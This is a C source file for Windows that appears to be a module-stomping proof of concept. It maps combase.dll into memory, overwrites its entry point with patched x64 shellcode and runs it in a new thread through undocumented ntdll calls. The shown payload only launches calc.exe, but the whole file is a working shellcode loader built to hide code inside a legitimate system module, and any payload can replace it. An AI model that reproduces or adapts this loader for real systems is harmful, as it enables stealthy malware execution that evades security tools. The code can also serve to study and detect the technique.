#include <windows.h>
#include <stdio.h>
#include <string.h>

#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

typedef LONG NTSTATUS;

typedef NTSTATUS(NTAPI* pNtCreateSection)(
    PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);

typedef NTSTATUS(NTAPI* pNtMapViewOfSection)(
    HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER,
    PSIZE_T, DWORD, ULONG, ULONG);

typedef NTSTATUS(NTAPI* pNtCreateThreadEx)(
    PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID,
    ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);

#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)
#define VICTIM_DLL L"C:\\Windows\\System32\\combase.dll"

unsigned char shellcode[] = {
    0x48, 0x83, 0xEC, 0x28,                         // sub rsp, 0x28
    0x48, 0x8D, 0x0D, 0x16, 0x00, 0x00, 0x00,       // lea rcx, [rip+0x16]
    0xBA, 0x01, 0x00, 0x00, 0x00,                   // mov edx, 1
    0x48, 0xB8,                                     // mov rax, imm64
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // ← patch aqui (offset 0x12)
    0xFF, 0xD0,                                     // call rax
    0x48, 0x83, 0xC4, 0x28,                         // add rsp, 0x28
    0xC3,                                           // ret
    'c','a','l','c','.','e','x','e', 0x00           // "calc.exe"
};

#define SHELLCODE_SIZE sizeof(shellcode)
#define PATCH_OFFSET   0x12

int main(void)
{
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    HMODULE hKernel32 = GetModuleHandleW(L"kernel32.dll");

    pNtCreateSection NtCreateSection = (pNtCreateSection)GetProcAddress(hNtdll, "NtCreateSection");
    pNtMapViewOfSection NtMapViewOfSection = (pNtMapViewOfSection)GetProcAddress(hNtdll, "NtMapViewOfSection");
    pNtCreateThreadEx NtCreateThreadEx = (pNtCreateThreadEx)GetProcAddress(hNtdll, "NtCreateThreadEx");
    FARPROC pWinExec = GetProcAddress(hKernel32, "WinExec");

    if (!NtCreateSection || !NtMapViewOfSection || !NtCreateThreadEx || !pWinExec) {
        printf("[-] Failed to resolve APIs\n");
        return -1;
    }

    printf("[+] WinExec @ 0x%p\n", pWinExec);
    memcpy(&shellcode[PATCH_OFFSET], &pWinExec, 8);

    HANDLE hFile = CreateFileW(VICTIM_DLL, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return -1;

    HANDLE hSection = NULL;
    NTSTATUS status = NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile);
    CloseHandle(hFile);
    if (!NT_SUCCESS(status)) return -1;

    PVOID mappedBase = NULL;
    SIZE_T viewSize = 0;
    status = NtMapViewOfSection(hSection, NtCurrentProcess(), &mappedBase, 0, 0, NULL, &viewSize, 1, 0, PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(status)) {
        CloseHandle(hSection);
        return -1;
    }

    printf("[+] Mapped at 0x%p\n", mappedBase);

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)mappedBase;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)mappedBase + dos->e_lfanew);
    ULONG_PTR entryPoint = (ULONG_PTR)mappedBase + nt->OptionalHeader.AddressOfEntryPoint;
    printf("[+] Entry Point @ 0x%p\n", (void*)entryPoint);

    printf("\n[*] Press ENTER to stomp...");
    getchar();

    DWORD oldProtect;
    VirtualProtect((LPVOID)entryPoint, SHELLCODE_SIZE, PAGE_READWRITE, &oldProtect);
    memcpy((void*)entryPoint, shellcode, SHELLCODE_SIZE);
    VirtualProtect((LPVOID)entryPoint, SHELLCODE_SIZE, oldProtect, &oldProtect);

    printf("[+] Stomped successfully\n");
    printf("[*] Press ENTER to execute (Calculator should open)...");
    getchar();

    HANDLE hThread = NULL;
    status = NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, NtCurrentProcess(),
        (PVOID)entryPoint, NULL, 0, 0, 0, 0, NULL);

    if (NT_SUCCESS(status)) {
        printf("[+] Thread created! Aguardando Calculadora...\n");
        WaitForSingleObject(hThread, 8000);
        CloseHandle(hThread);
    }
    else {
        printf("[-] NtCreateThreadEx failed: 0x%08X\n", status);
    }

    CloseHandle(hSection);
    printf("\n[+] Finished.\n");
    return 0;
}